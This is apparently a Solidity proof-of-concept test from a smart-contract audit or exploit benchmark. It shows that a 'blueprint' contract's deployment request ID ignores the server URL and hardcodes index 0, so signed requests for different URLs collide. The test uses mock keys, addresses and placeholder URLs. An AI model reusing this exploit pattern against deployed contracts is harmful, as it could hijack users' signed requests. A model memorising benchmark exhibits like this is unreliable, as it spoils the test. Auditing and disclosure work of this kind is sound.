// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64Proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        bytes memory sig1 = _sign(pk, pid, proposal, url1);

        vm.startPrank(relayer);
        bytes32 id1 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url1, sig1);
        vm.stopPrank();

        // The requestID derivation ignores serverURL and hardcodes index 0.
        // Compute what the requestID would be for url2 (same projectId, proposal,
        // timestamp, user, index 0) and assert it collides with id1.
        bytes32 expectedId2 = keccak256(
            abi.encodePacked(block.timestamp, signer, proposal, block.chainid, pid, uint256(0))
        );
        assertEq(id1, expectedId2, "requestID does not collide");
    }

    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
